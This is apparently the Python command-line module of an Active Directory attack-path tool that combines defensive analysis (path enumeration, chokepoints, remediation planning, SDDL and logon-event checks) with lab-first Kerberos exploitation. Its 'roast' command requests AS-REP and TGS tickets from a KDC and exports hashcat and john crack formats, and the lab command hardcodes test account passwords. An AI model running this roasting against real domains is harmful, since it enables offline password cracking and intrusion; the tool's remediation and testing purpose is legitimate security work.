"""Command line interface for the Active Directory attack path engine."""

from __future__ import annotations

import json
import sys
from pathlib import Path
from typing import Any

import typer
from rich.console import Console
from rich.table import Table

from . import __version__
from .engine.chokepoints import ChokepointAnalyzer
from .engine.paths import PathEngine
from .engine.remediation import GreedyPlanner, ILPPlanner, RemediationPlanner
from .engine.structural import PropagationSimulator, StructuralAnalyzer
from .exploit.chain import build_chain
from .exploit.client import KerberosClient
from .exploit.lab import LabAccount, LabKdc, LabRealm
from .exploit.sddl import analyze_sddl, parse_sddl
from .graph.graph import ADGraph
from .graph.model import EdgeKind
from .ingest.sharphound import SharpHoundIngestor
from .telemetry.sessions import SessionCorrelator, read_events

app = typer.Typer(
    name="adap",
    help="Active Directory attack path analysis, remediation and lab-first exploitation.",
    no_args_is_help=True,
    add_completion=False,
)
console = Console()
error_console = Console(stderr=True)

graph_app = typer.Typer(help="Graph ingestion and attack path analysis.", no_args_is_help=True)
exploit_app = typer.Typer(help="Lab-first Kerberos exploitation helpers.", no_args_is_help=True)
app.add_typer(graph_app, name="graph")
app.add_typer(exploit_app, name="exploit")


def _load_graph(path: Path) -> ADGraph:
    if not path.exists():
        error_console.print(f"[red]graph not found:[/red] {path}")
        raise typer.Exit(code=2)
    return ADGraph.read_json(path)


def _echo_json(payload: Any) -> None:
    console.print_json(json.dumps(payload, default=str))


def _edge_kinds(kinds: str | None) -> list[EdgeKind] | None:
    if not kinds:
        return None
    selected: list[EdgeKind] = []
    for item in kinds.split(","):
        name = item.strip()
        if not name:
            continue
        try:
            selected.append(EdgeKind(name))
        except ValueError:
            error_console.print(f"[red]unknown edge kind:[/red] {name}")
            raise typer.Exit(code=2) from None
    return selected or None


@app.command()
def version() -> None:
    """Print the package version."""
    console.print(f"adap {__version__}")


@graph_app.command("ingest")
def graph_ingest(
    output: Path = typer.Option(..., help="Where to write the merged graph JSON."),
    inputs: list[Path] = typer.Argument(..., help="SharpHound JSON files to ingest."),
) -> None:
    """Ingest SharpHound collections into a single graph."""
    ingestor = SharpHoundIngestor()
    try:
        graph = ingestor.ingest_files([str(path) for path in inputs])
        report = ingestor.report
    except Exception as exc:
        error_console.print(f"[red]ingestion failed:[/red] {exc}")
        raise typer.Exit(code=1) from exc
    graph.write_json(output)
    console.print(
        f"read [bold]{report.files_read}[/bold] file(s), "
        f"[bold]{report.nodes}[/bold] nodes, [bold]{report.edges}[/bold] edges"
    )
    if report.skipped_relationships:
        console.print(f"skipped relationships: {report.skipped_relationships}")
    for warning in report.warnings[:10]:
        console.print(f"[yellow]warning:[/yellow] {warning}")


@graph_app.command("stats")
def graph_stats(graph_path: Path = typer.Option(..., help="Graph JSON file.")) -> None:
    """Show node and edge counts for a graph."""
    graph = _load_graph(graph_path)
    _echo_json(graph.stats().to_dict())


@graph_app.command("paths")
def graph_paths(
    graph_path: Path = typer.Option(..., help="Graph JSON file."),
    source: str | None = typer.Option(None, help="Source node identifier."),
    target: str | None = typer.Option(None, help="Target node identifier."),
    kinds: str | None = typer.Option(None, help="Comma separated edge kinds to keep."),
    limit: int = typer.Option(10, help="Maximum paths to show per source and target pair."),
    maximum_depth: int = typer.Option(8, help="Maximum depth for exhaustive path search."),
) -> None:
    """Enumerate attack paths through a graph."""
    graph = _load_graph(graph_path)
    engine = PathEngine(graph, edge_kinds=_edge_kinds(kinds))
    if source and target:
        paths = engine.k_shortest_paths(source, target, k=limit)
    else:
        paths = engine.all_simple_paths(max_depth=maximum_depth, max_paths=2000)[:limit]
    if not paths:
        console.print("[yellow]no attack paths found[/yellow]")
        return
    for path in paths:
        console.print(f"[bold]{path.score:.3f}[/bold]  {' -> '.join(path.nodes)}")
        console.print(f"        kinds: {', '.join(path.kinds)}")


@graph_app.command("chokepoints")
def graph_chokepoints(
    graph_path: Path = typer.Option(..., help="Graph JSON file."),
    kinds: str | None = typer.Option(None, help="Comma separated edge kinds to keep."),
    top_n: int = typer.Option(15, help="How many chokepoints to report."),
    as_json: bool = typer.Option(False, "--json", help="Emit JSON instead of a table."),
) -> None:
    """Rank the objects that hold the most attack paths together."""
    graph = _load_graph(graph_path)
    analyzer = ChokepointAnalyzer(graph, edge_kinds=_edge_kinds(kinds))
    chokepoints = analyzer.analyze(top_n=top_n)
    if as_json:
        _echo_json([item.to_dict() for item in chokepoints])
        return
    table = Table(title="Chokepoints")
    table.add_column("node")
    table.add_column("label")
    table.add_column("paths", justify="right")
    table.add_column("betweenness", justify="right")
    table.add_column("connection", justify="right")
    table.add_column("disconnected", justify="right")
    table.add_column("score", justify="right")
    for item in chokepoints:
        table.add_row(
            item.node_id,
            item.label,
            str(item.shortest_path_hits),
            f"{item.betweenness:.4f}",
            f"{item.connection_score:.4f}",
            str(item.entries_disconnected),
            f"{item.score:.4f}",
        )
    console.print(table)


@graph_app.command("ml")
def graph_ml(
    graph_path: Path = typer.Option(..., help="Graph JSON file."),
    kinds: str | None = typer.Option(None, help="Comma separated edge kinds to keep."),
    eps: float = typer.Option(0.5, help="DBSCAN neighbourhood epsilon."),
    min_samples: int = typer.Option(3, help="DBSCAN minimum samples."),
) -> None:
    """Cluster the graph structurally and compare the clustering algorithms."""
    graph = _load_graph(graph_path)
    analyzer = StructuralAnalyzer(graph, edge_kinds=_edge_kinds(kinds))
    comparison = analyzer.run(eps=eps, min_samples=min_samples)
    _echo_json(comparison.to_dict())


@graph_app.command("propagate")
def graph_propagate(
    graph_path: Path = typer.Option(..., help="Graph JSON file."),
    kinds: str | None = typer.Option(None, help="Comma separated edge kinds to keep."),
    entries: list[str] | None = typer.Option(None, "--entry", help="Entry identity; repeatable."),
    targets: list[str] | None = typer.Option(None, "--target", help="Critical target; repeatable."),
    iterations: int = typer.Option(25, help="Maximum propagation rounds."),
    probability: float = typer.Option(0.35, help="Per edge infection probability."),
    repeats: int = typer.Option(30, help="Monte Carlo repetitions."),
    seed: int = typer.Option(1337, help="Random seed."),
) -> None:
    """Simulate how compromise propagates through the graph."""
    graph = _load_graph(graph_path)
    simulator = PropagationSimulator(graph, edge_kinds=_edge_kinds(kinds))
    result = simulator.simulate(
        entries=entries,
        targets=targets,
        iterations=iterations,
        infection_probability=probability,
        repeats=repeats,
        seed=seed,
    )
    _echo_json(result.to_dict())


@graph_app.command("remediate")
def graph_remediate(
    graph_path: Path = typer.Option(..., help="Graph JSON file."),
    kinds: str | None = typer.Option(None, help="Comma separated edge kinds to keep."),
    budget: float | None = typer.Option(None, help="Maximum intervention cost."),
    target_reduction: float = typer.Option(0.5, help="Risk reduction to aim for."),
    strategy: str = typer.Option("ilp", help="Planner to use: ilp or greedy."),
    max_service_impact: float = typer.Option(1.0, help="Maximum summed service impact."),
    as_json: bool = typer.Option(False, "--json", help="Emit JSON instead of a table."),
) -> None:
    """Choose remediation interventions that break the most attack paths."""
    graph = _load_graph(graph_path)
    planner = RemediationPlanner(graph, edge_kinds=_edge_kinds(kinds))
    candidates = planner.candidate_interventions()
    if strategy.lower() == "greedy":
        plan = GreedyPlanner(planner, budget=budget).solve(candidates, target_reduction)
    else:
        plan = ILPPlanner(
            planner, budget=budget, max_service_impact=max_service_impact
        ).solve(candidates, target_reduction)
    if as_json:
        _echo_json(plan.to_dict())
        return
    table = Table(title=f"Remediation plan ({plan.strategy})")
    table.add_column("intervention")
    table.add_column("node")
    table.add_column("cost", justify="right")
    table.add_column("risk reduction", justify="right")
    table.add_column("impact", justify="right")
    for item in plan.selected:
        table.add_row(
            item.label,
            item.node_id,
            f"{item.cost:.2f}",
            f"{item.risk_reduction:.4f}",
            f"{item.service_impact:.2f}",
        )
    console.print(table)
    console.print(
        f"cost {plan.total_cost:.2f} | risk reduction {plan.total_risk_reduction:.4f} | "
        f"entries disconnected {plan.entries_disconnected}/{plan.total_pairs} | "
        f"residual paths {plan.residual_paths} | {plan.solve_time_ms:.1f} ms"
    )


@graph_app.command("chain")
def graph_chain(
    graph_path: Path = typer.Option(..., help="Graph JSON file."),
    source: str = typer.Option(..., help="Source node identifier."),
    target: str = typer.Option(..., help="Target node identifier."),
    k: int = typer.Option(1, help="How many candidate paths to inspect."),
) -> None:
    """Turn an attack path into an ordered exploitation chain."""
    graph = _load_graph(graph_path)
    engine = PathEngine(graph)
    paths = engine.k_shortest_paths(source, target, k=k)
    if not paths:
        error_console.print("[red]no path found between those nodes[/red]")
        raise typer.Exit(code=1)
    for path in paths:
        chain = build_chain(path, graph)
        console.print(f"[bold]{chain.summary}[/bold]")
        table = Table(show_header=True, header_style="bold")
        table.add_column("#", justify="right")
        table.add_column("action")
        table.add_column("technique")
        table.add_column("target")
        table.add_column("state")
        for step in chain.steps:
            state = "ready" if step.ready else f"blocked by {', '.join(step.blocked_by)}"
            table.add_row(
                str(step.order),
                step.action,
                step.technique,
                step.target,
                state,
            )
        console.print(table)


@app.command("sessions")
def sessions(
    events: Path = typer.Option(..., help="JSONL or CSV file of Windows event records."),
) -> None:
    """Correlate Windows logon events into sessions and report anomalies."""
    try:
        records = list(read_events(events))
    except Exception as exc:
        error_console.print(f"[red]could not read events:[/red] {exc}")
        raise typer.Exit(code=1) from exc
    correlator = SessionCorrelator(records)
    sessions = list(correlator.build().values())
    report = correlator.report()
    table = Table(title="Logon sessions")
    table.add_column("session")
    table.add_column("user")
    table.add_column("computer")
    table.add_column("logon type", justify="right")
    table.add_column("processes", justify="right")
    for session in sessions:
        table.add_row(
            session.session_id,
            session.user,
            session.computer,
            str(session.logon_type),
            str(len(session.processes)),
        )
    console.print(table)
    _echo_json(report)


@app.command("sddl")
def sddl(
    descriptor: str = typer.Argument(..., help="The SDDL string to analyse."),
) -> None:
    """Analyse a security descriptor for dangerous access control entries."""
    try:
        parsed = parse_sddl(descriptor)
    except Exception as exc:
        error_console.print(f"[red]could not parse SDDL:[/red] {exc}")
        raise typer.Exit(code=1) from exc
    findings = analyze_sddl(descriptor)
    console.print(f"owner: {parsed.owner} | group: {parsed.group} | dacl entries: {len(parsed.dacl)}")
    if not findings:
        console.print("[green]no dangerous entries detected[/green]")
        return
    table = Table(title="Dangerous entries")
    table.add_column("severity")
    table.add_column("finding")
    table.add_column("principal")
    table.add_column("technique")
    table.add_column("description")
    for finding in findings:
        table.add_row(
            finding.severity,
            finding.finding_id,
            finding.principal,
            finding.technique,
            finding.description,
        )
    console.print(table)


@exploit_app.command("lab")
def exploit_lab(
    realm: str = typer.Option("LAB.LOCAL", help="Realm name for the lab KDC."),
    port: int = typer.Option(0, help="TCP port to bind, 0 picks a free port."),
    seconds: int = typer.Option(60, help="How long to serve before shutting down."),
) -> None:
    """Run the lab KDC that reproduces the credential exposure patterns."""
    lab_realm = LabRealm(realm=realm)
    lab_realm.add_account(LabAccount("alice", "AlicePassw0rd!", requires_preauth=True))
    lab_realm.add_account(
        LabAccount(
            "svc_web",
            "SvcWebPassw0rd!",
            spns=("http/web01.lab.local",),
            requires_preauth=True,
        )
    )
    lab_realm.add_account(LabAccount("svc_backup", "BackupPassw0rd!", requires_preauth=True))
    lab_realm.add_account(LabAccount("legacy", "LegacyPassw0rd!", requires_preauth=False))
    with LabKdc(lab_realm, port=port) as kdc:
        console.print(f"lab KDC listening on {kdc.host}:{kdc.port} for {realm}")
        console.print("[bold]accounts[/bold]")
        console.print("  alice / AlicePassw0rd! / pre-auth required")
        console.print("  svc_web / SvcWebPassw0rd! / spn http/web01.lab.local / pre-auth required")
        console.print("  svc_backup / BackupPassw0rd! / pre-auth required")
        console.print("  legacy / LegacyPassw0rd! / no pre-authentication (AS-REP roastable)")
        try:
            import time

            time.sleep(max(0, seconds))
        except KeyboardInterrupt:
            pass


@exploit_app.command("roast")
def exploit_roast(
    host: str = typer.Option("127.0.0.1", help="KDC host."),
    port: int = typer.Option(88, help="KDC port."),
    user: str | None = typer.Option(None, help="User to AS-REP roast."),
    password: str | None = typer.Option(None, help="Password for the user."),
    realm: str = typer.Option("LAB.LOCAL", help="Realm name."),
    spn: str | None = typer.Option(None, help="Service principal name to Kerberoast."),
    service_account: str | None = typer.Option(None, help="Account that owns the SPN."),
    no_preauth: bool = typer.Option(False, "--no-preauth", help="Omit PA-ENC-TIMESTAMP."),
    as_json: bool = typer.Option(False, "--json", help="Emit JSON instead of a table."),
) -> None:
    """Collect roastable Kerberos material from a KDC."""
    client = KerberosClient(host=host, port=port)
    exports = []
    try:
        session = None
        if user:
            if not password:
                error_console.print("[red]--password is required with --user[/red]")
                raise typer.Exit(code=2)
            session = client.request_as_req(user, password, realm, preauth=not no_preauth)
            exports.append(session.reply)
        if spn:
            if session is None:
                error_console.print("[red]--user and --password are required with --spn[/red]")
                raise typer.Exit(code=2)
            exports.append(client.request_tgs_req(session, spn))
    except Exception as exc:
        error_console.print(f"[red]roasting failed:[/red] {exc}")
        raise typer.Exit(code=1) from exc

    records = []
    for reply in exports:
        export = build_roast_export(reply, user, spn, service_account)
        records.append(
            {
                "kind": export.kind,
                "etype": export.etype,
                "username": export.username,
                "realm": export.realm,
                "spn": export.spn,
                "salt": export.salt,
                "hashcat_mode": export.mode,
                "hashcat": export.hashcat,
                "john": export.john,
            }
        )
    if as_json:
        _echo_json(records)
        return
    table = Table(title="Roastable material")
    table.add_column("kind")
    table.add_column("etype", justify="right")
    table.add_column("account")
    table.add_column("spn")
    table.add_column("hashcat")
    table.add_column("john")
    for record in records:
        table.add_row(
            record["kind"],
            str(record["etype"]),
            record["username"],
            record["spn"] or "-",
            record["hashcat"],
            record["john"],
        )
    console.print(table)


def build_roast_export(
    reply: Any,
    user: str | None,
    spn: str | None,
    service_account: str | None,
) -> Any:
    from .exploit.kerberos import MSG_TYPE_TGS_REP, roast_export

    is_tgs = getattr(reply, "msg_type", None) == MSG_TYPE_TGS_REP
    if is_tgs:
        account = service_account or user
        export_spn = spn or ""
    else:
        account = user
        export_spn = ""
    return roast_export(reply, spn=export_spn, service_account=account or "")


@app.command("serve")
def serve(
    host: str = typer.Option("127.0.0.1", help="Bind address for the API."),
    port: int = typer.Option(8000, help="Bind port for the API."),
    reload: bool = typer.Option(False, help="Reload on source changes."),
) -> None:
    """Serve the analysis API."""
    try:
        import uvicorn
    except ImportError:
        error_console.print("[red]uvicorn is required for `adap serve`[/red]")
        raise typer.Exit(code=1) from None
    uvicorn.run("adap.api:app", host=host, port=port, reload=reload)


def main() -> None:
    """Entry point used by the console script."""
    try:
        app()
    except KeyboardInterrupt:
        sys.exit(130)


if __name__ == "__main__":
    main()
